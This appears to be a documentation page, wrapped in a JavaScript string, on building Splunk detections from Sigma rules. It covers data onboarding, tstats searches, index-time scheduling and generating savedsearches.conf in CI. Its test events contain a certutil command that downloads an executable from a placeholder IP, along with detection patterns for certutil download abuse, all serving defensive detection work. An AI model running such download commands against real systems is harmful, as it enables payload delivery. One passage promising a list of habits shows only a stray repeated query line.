var e=`---
icon: splunk
title: Splunk
description: The path from a forwarder to an alert in Splunk, then Sigma rules converted, shipped as savedsearches.conf and tuned on it.
badges: ["windows / security", "windows / process_creation", "savedsearches", "tstats", "props.conf"]
---

Splunk stores raw events, works out most fields when a search runs, and detects by running searches on a schedule. So a converted rule that looks in the wrong index, expects another field name or skips late events returns nothing, and Splunk reports no error. The sections below follow an event from the forwarder to an alert, then ship one certutil rule along the same path.

> [!TIP] Page summary
> - Detections are scheduled searches on the search head, and nothing alerts on the host.
> - Start every search with a macro such as \`\` \`sigma_process_creation\` \`\` that names the index and source.
> - Use \`tstats\` over CIM data models for process rules, and raw searches for fields that only Sysmon has.
> - Schedule by arrival time with \`dispatch.index_earliest\`, after measuring lag.
> - Generate \`savedsearches.conf\` in CI, with the schedule, throttle and alert action merged in.
> - When a rule stays quiet, check the seven [alerting requirements](#alerting-setup).

## Splunk architecture

A Splunk detection is a saved search that the search head runs against the indexers, so nothing is detected on the host. The Universal Forwarder [can't search or alert](https://help.splunk.com/en/data-management/onboard-data-to-splunk-enterprise/forwarding-and-receiving-data/9.4/introduction-to-forwarding/types-of-forwarders). It only collects and sends.

<Flow title="From a host to an alert" mode="push" :steps="[
  { label: 'Universal Forwarder', kind: 'service', sub: 'collects, no detection', etl: ['extract', 'buffer'], group: 'Host', icon: 'splunk' },
  { label: 'Heavy Forwarder', kind: 'service', sub: 'optional, parses events', via: 'TCP 9997', etl: ['transform'], group: 'Splunk', icon: 'splunk' },
  { label: 'Indexer', kind: 'store', sub: 'parses and stores', via: 'TCP 9997', etl: ['transform', 'load'], group: 'Splunk', icon: 'splunk' },
  { label: 'Search head', kind: 'service', sub: 'scheduled searches', via: 'searches', accent: true, group: 'Splunk', icon: 'splunk' },
  { label: 'Alert action', kind: 'action', sub: 'webhook, email', via: 'results' },
]" />

| Server | Job | Configuration |
|---|---|---|
| Universal Forwarder | Reads event logs and files and sends them on | \`inputs.conf\` and \`outputs.conf\` ([Windows setup](/docs/sources/windows#splunk-universal-forwarder)) |
| Heavy Forwarder (optional) | Drops, masks or routes events before they reach the indexers, and runs add-ons that poll cloud APIs | \`inputs.conf\`, \`props.conf\`, \`transforms.conf\` |
| Indexer | Parses events that arrive unparsed, then stores them | \`indexes.conf\`, \`props.conf\`, \`transforms.conf\` |
| Search head | Extracts fields, runs scheduled searches and their actions | \`props.conf\`, \`macros.conf\`, \`savedsearches.conf\` |

In a small deployment one server is both indexer and search head, and [deployment layouts](#deployment-layouts) covers the larger ones. The searches here run on Splunk Enterprise without <Term note="Splunk Enterprise Security is a separate, paid product that runs on top of Splunk. It adds a triage queue and risk scoring. This guide doesn't cover it.">Splunk Enterprise Security</Term>.

### Splunk vocabulary

Splunk Enterprise has no separate object for a detection rule, so most of these terms describe where a search looks or what is saved around it.

| Term | Meaning |
|---|---|
| Index | A store of events with its own retention and access rights |
| Sourcetype | The format of an event, which decides how it is parsed and which fields it gets |
| Source | The file, channel or input it came from, such as \`WinEventLog:Security\` |
| Add-on | An app that parses one product's events and names their fields |
| CIM | The Common Information Model, a set of shared field names that add-ons map to |
| Data model | CIM fields over many sourcetypes. Once accelerated, \`tstats\` reads its summaries instead of raw events |
| Macro | A named piece of SPL (Search Processing Language) that searches reuse |
| Saved search | A named search. A schedule, a trigger condition and an action turn it into an alert |

## Getting data in

Splunk splits and timestamps an event once, when it is indexed, and extracts its fields again in every search. A wrong timestamp stays wrong, while a corrected field name also applies to old events.

### Props and transforms

\`props.conf\` holds index-time and search-time settings side by side, and the kind decides which server needs the stanza. Longer rules go in \`transforms.conf\`, which \`props.conf\` refers to.

| Time | Applied by | Settings | Takes effect on |
|---|---|---|---|
| Index time | The first heavy forwarder or indexer that receives the event | \`LINE_BREAKER\`, \`SHOULD_LINEMERGE\`, \`TIME_PREFIX\`, \`TIME_FORMAT\`, \`TZ\`, \`TRUNCATE\`, \`TRANSFORMS-\` | New events only |
| Search time | The search head | \`EXTRACT-\`, \`REPORT-\`, \`KV_MODE\`, \`FIELDALIAS-\`, \`EVAL-\`, \`LOOKUP-\` | Every search, old events included |

Set line and time parsing yourself for every in-house sourcetype. Splunk guesses both if you don't. This VPN gateway logs one line per event, and the transform drops debug lines before they count against the licence.

\`\`\`ini [Hand-written: props.conf on the heavy forwarder or indexer]
[contoso:vpn]
SHOULD_LINEMERGE = false
LINE_BREAKER = ([\\r\\n]+)
TIME_PREFIX = ^
TIME_FORMAT = %Y-%m-%dT%H:%M:%S.%3N%z
MAX_TIMESTAMP_LOOKAHEAD = 30
TRUNCATE = 20000
TRANSFORMS-drop = contoso_vpn_drop_debug
\`\`\`

\`\`\`ini [Hand-written: transforms.conf beside it]
[contoso_vpn_drop_debug]
REGEX = \\blevel=debug\\b
DEST_KEY = queue
FORMAT = nullQueue
\`\`\`

On the search head, aliases give the fields the names your Sigma rules use. \`ASNEW\` leaves a field alone when the event already has one by that name.

\`\`\`ini [Hand-written: props.conf on the search head]
[contoso:vpn]
FIELDALIAS-sigma = user ASNEW User src_ip ASNEW SourceIp

[XmlWinEventLog]
FIELDALIAS-sigma = EventCode ASNEW EventID
\`\`\`

Common products don't need any of this. Their Splunkbase add-ons parse and name the fields already. Your changes to an add-on belong in its \`local/\` folder, as an upgrade replaces \`default/\`.

Use \`btool\` when a setting has no effect. \`splunk btool props list contoso:vpn --debug\` prints the merged stanza and the file behind each line, so you can see whether another app overrides yours or the stanza is on the wrong server.

| Task | Guide |
|---|---|
| Find the server a setting belongs on | [Configuration parameters and the data pipeline](https://help.splunk.com/en/data-management/splunk-enterprise-admin-manual/9.4/administer-splunk-enterprise-with-configuration-files/configuration-parameters-and-the-data-pipeline) |
| Set up a new sourcetype, with a worked example | [Splunk Lantern: Configuring new source types](https://lantern.splunk.com/Splunk_Platform/Product_Tips/Data_Management/Configuring_new_source_types) |
| Drop or route events | [Route and filter data](https://help.splunk.com/en/data-management/onboard-data-to-splunk-enterprise/forwarding-and-receiving-data/9.4/perform-advanced-configuration/route-and-filter-data) |
| Work out why an alias or lookup sees no value | [The sequence of search-time operations](https://help.splunk.com/en/splunk-enterprise/manage-knowledge-objects/knowledge-management-manual/9.4/get-started-with-knowledge-objects/the-sequence-of-search-time-operations) |

### Windows data in Splunk

Converted Windows rules look for \`EventID\`, while the [Splunk Add-on for Microsoft Windows](https://splunkbase.splunk.com/app/742) extracts \`EventCode\`. The \`source\` differs too. It changes with each input's \`renderXml\` setting, and most estates have both forms, so a pipeline or a field alias has to cover the event number and the source together.

| Input | \`source\` | Notes |
|---|---|---|
| Classic (\`renderXml = false\`) | \`WinEventLog:Security\` | What the \`splunk_windows\` pipeline expects. |
| XML (\`renderXml = true\`) | \`XmlWinEventLog:Security\` | Pipelines that hard-code \`WinEventLog:\` miss it. |
| Sysmon | \`XmlWinEventLog:Microsoft-Windows-Sysmon/Operational\` | Rendered as XML. Field names match Sigma's. |

Write a pipeline with your own \`source\` names. Only \`splunk_windows\` rewrites \`EventID\` and adds a source, and it expects the classic one, while ESCU's [\`wineventlog_security\` macro](https://github.com/splunk/security_content/blob/develop/macros/wineventlog_security.yml) matches both names.

\`\`\`sigma live targets="splunk@splunk_windows,splunk@windows-audit,splunk"
title: Failed network logons
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    LogonType: 3
  condition: selection
\`\`\`

## Searching

The index, source and time range decide how many events Splunk has to read, so a fast search names all three. Leading wildcards such as \`Image="*\\\\certutil.exe"\`, which Sigma's \`endswith\` produces, can't use the index and force a scan of every event in the window. Data models avoid that scan.

Field names are case-sensitive. Values aren't, so \`CommandLine="*urlcache*"\` matches \`URLCACHE\`, while \`commandline=...\` matches nothing.

### Pick the pipeline

Choose the pipeline by the product that records process starts. Each one needs a different event number and field names. Compare the four in the target menu.

\`\`\`sigma live targets="splunk,splunk@sysmon,splunk@windows-audit,splunk@splunk_cim"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`

| Pipeline | Adds | Use when |
|---|---|---|
| none | nothing | You alias fields yourself in \`props.conf\`. |
| \`sysmon\` | \`EventID=1\` | Sysmon via the [Splunk Add-on for Sysmon](https://splunkbase.splunk.com/app/5709). |
| \`windows-audit\` | \`EventID=4688\`, \`Image\` becomes \`NewProcessName\` | Security 4688 only. No \`OriginalFileName\` exists there, so that branch can't match. |
| \`splunk_cim\` | \`Processes.*\` data model fields | You search accelerated [CIM](https://help.splunk.com/en/data-management/common-information-model/8.9/data-models/endpoint) (Common Information Model) data with \`tstats\`. |

Use \`sysmon\` for raw searches. For rules that run often, use \`splunk_cim\`, as the data model also covers every EDR (endpoint detection and response) product that feeds it.

<Cards>
<Card href="/docs/data-quality/field-mapping">Stack your own pipeline on top of these.</Card>
</Cards>

### Data models and tstats

\`tstats\` over an [accelerated](https://help.splunk.com/en/splunk-enterprise/manage-knowledge-objects/knowledge-management-manual/9.4/use-data-summaries-to-accelerate-searches/accelerate-data-models) data model is the cheapest way to run a process rule every few minutes. It reads summaries instead of raw events. The live editor shows the default format, so this is \`sigma convert -t splunk -p splunk_cim -f data_model\` for a certutil rule, with line breaks added.

\`\`\`spl [sigma-cli output, data_model format]
| tstats summariesonly=false allow_old_summaries=true fillnull_value="null"
    count min(_time) as firstTime max(_time) as lastTime
    from datamodel=Endpoint.Processes
    where Processes.process_path="*\\\\certutil.exe" Processes.process="*urlcache*"
    by Processes.process Processes.dest Processes.process_current_directory
       Processes.process_path Processes.process_integrity_level
       Processes.original_file_name Processes.parent_process
       Processes.parent_process_path Processes.parent_process_guid
       Processes.parent_process_id Processes.process_guid Processes.process_id
       Processes.user
| \`drop_dm_object_name(Processes)\`
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(firstTime)
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(lastTime)
\`\`\`

Keep \`summariesonly=false\` unless your window ends a few minutes in the past. It reads raw events for any range that acceleration hasn't summarised yet, which is slower but complete.

> [!WARNING] Regular expressions run after tstats
> The backend moves a \`|re\` modifier to a \`| regex\` command after \`tstats\`. A rule whose only strong condition is a regular expression gets no speed from the data model.

### Fields outside the data model

Rules on Sysmon-only fields have to stay raw searches. \`Endpoint.Processes\` has no field for a file's description, its company name or its hashes as Sysmon writes them, and \`splunk_cim\` refuses any Sigma field it can't map. Switch this rule between \`splunk\` and \`splunk@splunk_cim\` to see the error.

\`\`\`sigma live targets="splunk,splunk@splunk_cim" fails="splunk@splunk_cim" focus="8-10"
title: Renamed certutil downloads a file
id: 0b7c2e5a-4f1d-4b8e-9c3a-6d2e1f0a9b84
logsource:
  product: windows
  category: process_creation
detection:
  selection_pe:
    - OriginalFileName: 'CertUtil.exe'
    - Description: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains: 'urlcache'
  filter_main_name:
    Image|endswith: '\\certutil.exe'
  condition: all of selection_* and not filter_main_name
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker downloads a payload with a renamed copy of certutil", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "The real certutil in System32 downloads a file under its own name", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "A renamed copy of certutil hashes a file without downloading anything", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -hashfile a.exe SHA256"}
]
\`\`\`

\`Description\` is the field that stops it. Delete that line and the rule converts, as \`OriginalFileName\` maps to \`Processes.original_file_name\`.

## Alerting

An alert is a saved search with a schedule, a trigger condition and an action. The settings below are all keys in \`savedsearches.conf\`, which [CI writes for you](#ship-as-savedsearchesconf).

### Alerting setup

A converted rule alerts only when all seven of these are in place. Splunk stays quiet about most of the failures, so check them in this order.

| Requirement | Where it is set | Check |
|---|---|---|
| Events reach an index | \`inputs.conf\`, \`outputs.conf\` | \`\\| tstats count where index=* by index, source, sourcetype\` lists the source |
| Events have the right time and boundaries | [\`props.conf\`](#props-and-transforms), index time | [Lag by sourcetype](#measure-lag) shows no negative or hour-sized values |
| Fields have the names the rule uses | \`props.conf\` on the search head, or a Sigma [pipeline](#pick-the-pipeline) | \`\\| fieldsummary\` over a day of the source lists \`Image\` or \`EventCode\` |
| The search's owner may read the index and schedule searches | \`srchIndexesAllowed\` and the \`schedule_search\` capability in [\`authorize.conf\`](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/authorize.conf.spec) | Run the search logged in as that owner |
| The search is scheduled over a window wider than the lag | [\`savedsearches.conf\`](#ship-as-savedsearchesconf) | \`enableSched = 1\`, a \`cron_schedule\` and a trigger condition |
| An action is attached | [\`action.webhook = 1\`](#alert-actions) or another action | Trigger the rule with a test event and look for it in the receiving tool |
| The scheduler ran the search | Search head capacity | The [scheduler log](/docs/detection-as-code/deployment#rule-executed) shows no \`skipped\` runs |

### Search by index time

Schedule by arrival time, or a search misses each event that reaches Splunk after its window has run ([late events](/docs/time#late-events)). Splunk keeps both times, \`_time\` for when the event happened and \`_indextime\` for when it was indexed. This pipeline sets the window with \`_index_earliest\` and \`_index_latest\`, and adds a field that shows how late each event was.

\`\`\`sigma live targets="splunk"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`
\`\`\`yaml pipeline focus="6-8,13"
name: Splunk index-time window
priority: 100
allowed_backends:
  - splunk
vars:
  earliest: -24h
  index_earliest: -15m@m
  index_latest: '@m'
postprocessing:
  - id: splunk_index_time
    type: simple_template
    template: |-
      earliest={pipeline.vars[earliest]} _index_earliest={pipeline.vars[index_earliest]} _index_latest={pipeline.vars[index_latest]} {query}
      | eval index_lag_seconds=_indextime-_time
      | sort 0 - _indextime
\`\`\`

| Setting | Value | Reason |
|---|---|---|
| \`_index_earliest\` | \`-15m@m\` | It matches the schedule, so every arrival is searched once. |
| \`_index_latest\` | \`@m\` | It snaps to the minute, so runs neither overlap nor leave a gap. |
| \`earliest\` | \`-24h\` | Splunk still prunes buckets by \`_time\`, so this sets how late an event can be and still be found. Keep it wide. |

ESCU's [default schedule](https://github.com/splunk/contentctl/blob/main/contentctl/templates/deployments/escu_default_configuration_ttp.yml) searches \`-70m@m\` to \`-10m@m\` every hour instead, which absorbs ten minutes of lag and no more. Neither approach finds an event stamped in the future, so fix timestamp parsing for any source with negative lag.

### Measure lag

Set \`earliest\` from your worst forwarder's lag. This search covers a day of every index without opening a raw event, because \`tstats\` reads \`_indextime\` from the index files.

\`\`\`spl [Lag by sourcetype]
| tstats max(_indextime) as indextime where index=* earliest=-24h
    by index, sourcetype, _time span=1s
| eval lag=indextime-_time
| stats perc95(lag) as p95 max(lag) as worst by index, sourcetype
| sort - p95
\`\`\`

Run it as a daily report. A \`p95\` above your schedule interval means searches by \`_time\` already miss that source's events, and a \`worst\` that jumps from minutes to hours usually means a forwarder stopped and caught up.

### Throttle per host

Throttle on \`dest\` and \`user\` together, so one noisy host can't silence the others. With \`alert.suppress.fields = dest,user\`, the first result for a pair alerts and the pair then stays quiet for \`alert.suppress.period\`, while an empty field list throttles the whole search, so the first host to match in an outbreak silences the rest. Per-result throttling also needs \`alert.digest_mode = 0\`, as digest mode treats each run as one alert.

### Alert actions

A triggered search sends its results on through an alert action, set as \`action.<name> = 1\` plus parameters.

| Action | Use |
|---|---|
| \`webhook\` | Posts JSON to a case system, chat or automation tool |
| \`email\` | Sends the result with a link to the search, for a small team without a case system |
| \`summary_index\` | Writes results to another index, so a second search can [combine weak signals](/docs/correlation#chaining-weak-signals) |
| \`lookup\` | Appends results to a lookup file, such as a list of hosts already seen |
| Add-on actions | Jira, ServiceNow and PagerDuty publish theirs on Splunkbase |

Keep \`alert.digest_mode = 0\` for webhooks too, as their payload carries only the [first result row](https://help.splunk.com/en/splunk-enterprise/alert-and-respond/alerting-manual/9.4/configure-alert-actions/use-a-webhook-alert-action). In digest mode, a search that finds ten hosts reports one of them. Since version 9.0 the URL also has to match the [webhook allow list](https://help.splunk.com/en/splunk-enterprise/alert-and-respond/alerting-manual/9.4/configure-webhook-allow-list). An empty list allows every URL.

\`\`\`ini [Hand-written: alert_actions.conf on the search head]
[webhook]
enable_allowlist = true
allowlist.soar = ^https:\\/\\/hooks\\.example\\.com\\/splunk$
\`\`\`

Set \`alert.track = 1\` as well, so an alert stays on the Triggered Alerts page when the webhook endpoint is down.

## Shipping Sigma rules

Generate \`savedsearches.conf\` in CI and ship it in an app, as searches edited in the UI have no review and no history. The converter writes the search, and a short script adds the index, schedule, throttle and action.

### One macro per log source

A macro tells each search where to look, and it lets the data owners move an index without touching your rules. Converted searches name no index, so without one Splunk searches the owning role's default indexes. This pipeline starts each search with a macro named after the rule's log source.

\`\`\`sigma live targets="splunk@sysmon,splunk"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`
\`\`\`yaml pipeline focus="9"
name: Sigma log source macros
priority: 100
allowed_backends:
  - splunk
postprocessing:
  - id: logsource_macro
    type: template
    template: |-
      \`sigma_{{ rule.logsource.category or rule.logsource.service }}\` {{ query }}
\`\`\`

The app's \`macros.conf\` holds one stanza per Sigma category or service. A rule whose category has no macro fails with an unknown macro error on its first run.

\`\`\`ini [Hand-written: macros.conf]
[sigma_process_creation]
definition = index=edr source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"

[sigma_security]
definition = index=wineventlog (source="WinEventLog:Security" OR source="XmlWinEventLog:Security")
\`\`\`

### Ship as savedsearches.conf

A short Python step builds the file, because the converter's own \`savedsearches\` format can't set a cron schedule, throttling or an action. It converts each rule with the macro pipeline above, saved as \`macro.yml\`, and merges in settings from a \`splunk.yml\` next to the rules. Rule IDs override the defaults.

\`\`\`yaml [splunk.yml]
default:
  cron_schedule: '*/15 * * * *'
  dispatch.earliest_time: -24h
  dispatch.latest_time: now
  dispatch.index_earliest: -15m@m
  dispatch.index_latest: '@m'
  alert.digest_mode: 0
  alert.suppress: 1
  alert.suppress.period: 1h
  alert.suppress.fields: dest,user
  action.webhook: 1
  action.webhook.param.url: https://hooks.example.com/splunk
0b7c9d4e-2f1a-4c3b-8e5d-6a7f8b9c0d1e:  # Certutil download
  alert.suppress.period: 4h
\`\`\`

\`\`\`python [merge.py]
"""Convert rules/ for Splunk and merge each rule with its settings from splunk.yml.

    python3 merge.py rules/*.yml > savedsearches.conf
"""
import sys
import yaml
from sigma.backends.splunk import SplunkBackend
from sigma.collection import SigmaCollection
from sigma.pipelines.sysmon import sysmon_pipeline
from sigma.processing.pipeline import ProcessingPipeline

macros = ProcessingPipeline.from_yaml(open("macro.yml").read())
backend = SplunkBackend(sysmon_pipeline() + macros)
settings = yaml.safe_load(open("splunk.yml"))

for rule in SigmaCollection.load_ruleset(sys.argv[1:]).rules:
    conf = {
        "description": rule.description,
        "search": backend.convert_rule(rule)[0],
        "enableSched": 1,
        "counttype": "number of events",
        "relation": "greater than",
        "quantity": 0,
        **settings["default"],
        **settings.get(str(rule.id), {}),
    }
    print(f"[{rule.title}]")
    for key, value in conf.items():
        print(f"{key} = {value}")
    print()
\`\`\`

The stanza for the certutil rule has its four-hour throttle from the override, and the index-time window in [\`dispatch.index_earliest\`](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/savedsearches.conf.spec) and \`dispatch.index_latest\`.

\`\`\`ini [merge.py output]
[Certutil download]
description = Certutil fetching a file from a URL.
search = \`sigma_process_creation\` EventID=1 (Image="*\\\\certutil.exe" OR OriginalFileName="CertUtil.exe") (CommandLine="*-urlcache*" OR CommandLine="*/urlcache*" OR CommandLine="*–urlcache*" OR CommandLine="*—urlcache*" OR CommandLine="*―urlcache*")
enableSched = 1
counttype = number of events
relation = greater than
quantity = 0
cron_schedule = */15 * * * *
dispatch.earliest_time = -24h
dispatch.latest_time = now
dispatch.index_earliest = -15m@m
dispatch.index_latest = @m
alert.digest_mode = 0
alert.suppress = 1
alert.suppress.period = 4h
alert.suppress.fields = dest,user
action.webhook = 1
action.webhook.param.url = https://hooks.example.com/splunk
\`\`\`

Run the script in the same job as the [CI](/docs/detection-as-code/deployment) conversion check. Fail the job when two rules share a title. Splunk merges stanzas with the same name, so one rule would overwrite the other's search.

> [!TIP] Spread the quarter-hour pile-up
> Rules on \`*/15 * * * *\` all start at :00, :15, :30 and :45, and the scheduler skips whatever it can't fit. Add \`allow_skew: 5m\` to the \`default\` block and keep the plain cron. Each search's skew stays constant between runs, so its index-time windows still line up. Splunk's [schedule windows vs. skewing](https://www.splunk.com/en_us/blog/platform/schedule-windows-vs-skewing.html) post prefers \`schedule_window\` for searches that can start late.

## Tuning and hunting

### Lookups or Sigma filters

Exclusions for one rule belong in a Sigma filter. Use a lookup for lists of hosts or people that another team owns, and accept that an edit in the Splunk UI has no review and no history.

| Exclusion | Home | Owner |
|---|---|---|
| Vulnerability scanners, jump hosts, VIP users | Lookup, read by the rule's \`_filter\` macro | Asset team, outside Git |
| "The deployment agent runs certutil against our package server" | [Sigma filter](/docs/filtering) next to the rule | Detection team, reviewed in the pull request |

Match the parent's full path and the start of the URL in the deployment agent's filter. One that only looks for \`pkg.contoso.com\` in the command line also hides \`http://203.0.113.7/pkg.contoso.com/beacon.exe\`, an attacker's own URL. [Filtering false positives](/docs/filtering#tune-without-editing) works through an example.

### Hunting in Splunk

Hunt by counting hosts per behaviour and reading the rarest results first. This hand-written query does it for parent and child processes. SigmaHQ's [\`rules-threat-hunting/\`](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting) gives you more behaviours to convert and count over 30 days.

\`\`\`spl [hand-written hunt]
| tstats summariesonly=true count dc(Processes.dest) as hosts
    from datamodel=Endpoint.Processes
    where Processes.process_name IN ("certutil.exe", "mshta.exe", "rundll32.exe")
    by Processes.parent_process_name Processes.process_name
| where hosts < 3
| sort hosts
\`\`\`

When the hunt finds something real, write the narrow version back into Sigma so it runs on every backend.

### Learning from ESCU

Splunk's [security_content](https://github.com/splunk/security_content) repository, shipped as ESCU (Enterprise Security Content Update), is the best reference for a finished Splunk detection. Most of its detections share one shape.

\`\`\`spl [ESCU pattern]
| tstats \`security_content_summariesonly\` count min(_time) as firstTime
    from datamodel=Endpoint.Processes
    where Processes.process_name="certutil.exe" Processes.process="*urlcache*"
    by Processes.dest Processes.user Processes.process
| \`drop_dm_object_name(Processes)\`
| \`certutil_download_filter\`
\`\`\`

Copy these habits into your own rules.

| tstats \`security_content_summariesonly\` count min(_time) as firstTime

Compare each converted Sigma rule with the ESCU detection for the same technique, such as [Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml), and borrow its drilldowns.

## Deployment layouts

The layout decides whether alerts keep coming when a server fails. Splunk publishes [validated architectures](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/topology-selection-guidance) with a code for each one, where the letter describes the indexers and the number describes the search heads.

| Code | Layout | Choose it when |
|---|---|---|
| [S1](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/single-server-deployment-s1) | One server indexes and searches | You ingest under about 300 GB a day and can be without Splunk for a while |
| [D1](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/distributed-non-clustered-deployment-d1--d11) | Two or more separate indexers, one search head | Ingest is larger, and searches may miss an indexer's data while it is down |
| [C1](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/distributed-clustered-deployment---single-site-c1--c11) | An indexer cluster that keeps copies, one search head | Every event has to stay searchable when an indexer fails |
| [C3](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/distributed-clustered-deployment-with-shc---single-site-c3--c13) | An indexer cluster and at least three clustered search heads | Alerts have to keep running when a search head fails, or you run more than about 50 searches at once |
| [M2 to M4](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/distributed-clustered-deployment---multisite-m2--m12) | Clusters across two or more sites | Alerting has to survive the loss of a data centre |

Use C3 when somebody is paged from Splunk, and S1 for a lab or a small team. Splunk's questionnaire sends threat detection to a clustered indexer tier, because a gap in search results is a missed alert. C1 meets that need but still has a single search head, and alerting stops with it.

### Layouts to avoid

Splunk's own guidance warns about each of these common layouts, which lose, delay or duplicate the events that rules depend on.

| Layout | Effect on detections | Replacement |
|---|---|---|
| Firewalls sending syslog straight to a Splunk TCP or UDP port | Events sent during a restart are lost. Splunk [strongly discourages it](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/getting-data-in-forwarding-and-preprocessing/syslog-data-collection) | A syslog server writing files for a Universal Forwarder, or Splunk Connect for Syslog |
| Hundreds of forwarders behind one or two heavy forwarders | A few indexers get most of the data and events queue up, so searches slow down and [lag](#measure-lag) grows | Direct forwarding, or a tier sized with the [intermediate routing guide](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/getting-data-in-forwarding-and-preprocessing/intermediate-data-routing-using-universal-and-heavy-forwarders) |
| An active and a standby forwarder that both hold the same syslog | A failover can index events twice, which inflates every count-based rule | Several active syslog servers behind a load balancer |

### Splunk on Kubernetes

The [Splunk Operator for Kubernetes](https://github.com/splunk/splunk-operator) deploys S1, C1, C3 and the multisite layouts from custom resources, and Splunk supports it in production. Avoid D1 there. Production needs SmartStore, which keeps indexed data in object storage, as much hardware as virtual machines would, and Universal Forwarders deployed outside the operator. Its [validated architecture](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/applied-svas/splunk-operator-for-kubernetes) lists the other limits.

## References

- [pySigma Splunk backend](https://github.com/SigmaHQ/pySigma-backend-splunk)
- [Splunk Add-on for Microsoft Windows](https://splunkbase.splunk.com/app/742)
- [Splunk Add-on for Sysmon](https://splunkbase.splunk.com/app/5709)
- [Splunk CIM overview](https://help.splunk.com/en/data-management/common-information-model/8.9/introduction/overview-of-the-splunk-common-information-model)
- [Splunk CIM: Endpoint data model](https://help.splunk.com/en/data-management/common-information-model/8.9/data-models/endpoint)
- [Splunk: Accelerate data models](https://help.splunk.com/en/splunk-enterprise/manage-knowledge-objects/knowledge-management-manual/9.4/use-data-summaries-to-accelerate-searches/accelerate-data-models)
- [Splunk: tstats](https://help.splunk.com/en/splunk-enterprise/search/spl-search-reference/9.4/search-commands/tstats)
- [Splunk: Write better searches](https://help.splunk.com/en/splunk-enterprise/search/search-manual/9.4/optimizing-searches/write-better-searches)
- [Splunk: Time modifiers (_index_earliest)](https://help.splunk.com/en/splunk-enterprise/search/spl-search-reference/9.4/time-format-variables-and-modifiers/time-modifiers)
- [Splunk: savedsearches.conf spec (9.4)](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/savedsearches.conf.spec)
- [Splunk: props.conf spec (9.4)](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/props.conf.spec)
- [Splunk: transforms.conf spec (9.4)](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/transforms.conf.spec)
- [Splunk: alert_actions.conf spec (9.4)](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/alert_actions.conf.spec)
- [Splunk: Validated architectures, topology selection](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/topology-selection-guidance)
- [Splunk: Validated architecture for the Splunk Operator](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/applied-svas/splunk-operator-for-kubernetes)
- [Splunk: Syslog data collection](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/getting-data-in-forwarding-and-preprocessing/syslog-data-collection)
- [Splunk: Configuration parameters and the data pipeline](https://help.splunk.com/en/data-management/splunk-enterprise-admin-manual/9.4/administer-splunk-enterprise-with-configuration-files/configuration-parameters-and-the-data-pipeline)
- [Splunk Lantern: Configuring new source types](https://lantern.splunk.com/Splunk_Platform/Product_Tips/Data_Management/Configuring_new_source_types)
- [Splunk: Use a webhook alert action](https://help.splunk.com/en/splunk-enterprise/alert-and-respond/alerting-manual/9.4/configure-alert-actions/use-a-webhook-alert-action)
- [Splunk: Throttle alerts](https://help.splunk.com/en/splunk-enterprise/alert-and-respond/alerting-manual/9.4/manage-alert-trigger-conditions-and-throttling/throttle-alerts)
- [Splunk: Schedule windows vs. skewing](https://www.splunk.com/en_us/blog/platform/schedule-windows-vs-skewing.html)
- [Splunk: Are you skipping? Please read](https://www.splunk.com/en_us/blog/tips-and-tricks/are-you-skipping-please-read.html?locale=en_us)
- [Splunk contentctl: ESCU default TTP schedule](https://github.com/splunk/contentctl/blob/main/contentctl/templates/deployments/escu_default_configuration_ttp.yml)
- [Splunk security_content (ESCU)](https://github.com/splunk/security_content)
- [ESCU: wineventlog_security macro](https://github.com/splunk/security_content/blob/develop/macros/wineventlog_security.yml)
- [ESCU: summariesonly_config macro](https://github.com/splunk/security_content/blob/develop/macros/summariesonly_config.yml)
